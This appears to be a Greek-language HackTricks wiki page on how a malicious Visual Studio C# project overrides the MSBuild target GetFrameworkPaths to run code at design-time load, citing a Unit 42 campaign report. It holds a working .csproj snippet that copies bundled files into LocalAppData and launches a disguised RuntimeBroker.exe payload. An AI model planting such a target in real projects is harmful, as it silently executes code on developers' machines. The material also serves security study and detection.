# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Εκτέλεση MSBuild κατά τη φόρτωση έργου Visual Studio

{{#include ../banners/hacktricks-training.md}}

Το άνοιγμα ενός έργου C# στο Visual Studio δεν είναι παθητική ανάγνωση. Η μεταγλώττιση σχεδιαστικού χρόνου καλεί ονομασμένους στόχους MSBuild για να αρχικοποιήσει το IntelliSense, τις αναφορές και τον εντοπισμό σφαλμάτων **πριν** ο προγραμματιστής επιλέξει «Δημιουργία» ή «Εκτέλεση». Το `GetFrameworkPaths` είναι ένας από αυτούς τους στόχους. Ένα έργο που τον επαναορίζει μπορεί να μετατρέψει τη φόρτωση του έργου σε εκτέλεση κώδικα με τα δικαιώματα του χρήστη, χωρίς να απαιτείται ξεχωριστό κλικ σε ωφέλιμο φορτίο.<sup>[[1]](#references)[[2]](#references)</sup>

Το έργο που αναφέρθηκε δήλωνε αρχεία πόρων και κατόπιν χρησιμοποιούσε τα `MakeDir`, `Copy` και `Exec` μέσα στον αντικαταστατικό του στόχο, για να τοποθετήσει σε κατάλληλο σημείο και να εκκινήσει ένα ωφέλιμο φορτίο που βρισκόταν στον ίδιο κατάλογο. Αυτό το περιορισμένο απόσπασμα διατηρεί τη διαδρομή εκτέλεσης που παρουσιάζεται στο Σχήμα 6 της πηγής· ανήκει μέσα σε ένα `.csproj`, όχι σε ένα αυτόνομο αρχείο XML.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**Η σειρά των εισαγωγών έχει σημασία:** Το MSBuild χρησιμοποιεί τον *τελευταίο* ορισμό ενός target. Δεν είναι εγγυημένο ότι ένα target που έχει γραφτεί σε ένα αρχείο έργου θα αντικαταστήσει το target της Microsoft, αν μια μεταγενέστερη εισαγωγή το επαναορίζει. Τα έργα τύπου SDK που χρησιμοποιούν το `<Project Sdk="...">` εισάγουν έμμεσα τα targets του SDK μετά το σώμα του έργου, επομένως εξετάστε τη σειρά εισαγωγών που έχει αξιολογηθεί αντί να υποθέτετε ότι αυτή η ακριβής παράκαμψη λειτουργεί σε κάθε έργο. Η εντολή `MSBuild.exe -preprocess:expanded.xml project.csproj` επεκτείνει τις εισαγωγές χωρίς να δημιουργήσει το έργο και μπορεί να βοηθήσει στον εντοπισμό του αποτελεσματικού ορισμού του target.<sup>[[3]](#references)[[4]](#references)</sup>

Αυτή είναι μια επιφάνεια εκτέλεσης έργου προγραμματιστή, όχι εγκατάσταση επέκτασης VSIX και από μόνη της δεν αποτελεί κλιμάκωση προνομίων. Αν το τοποθετημένο εκτελέσιμο χρησιμοποιεί ένα κακόβουλο γειτονικό `.exe.config` ή DLL, συνεχίστε με την [παραβίαση AppDomainManager και την πλευρική φόρτωση DLL](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/).

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Unit 42 - Η εκστρατεία Blinder Tunnel στοχεύει ιρακινές υποδομές](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Ενσωμάτωση στο Visual Studio (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - Targets του MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - Αναφορά γραμμής εντολών του MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
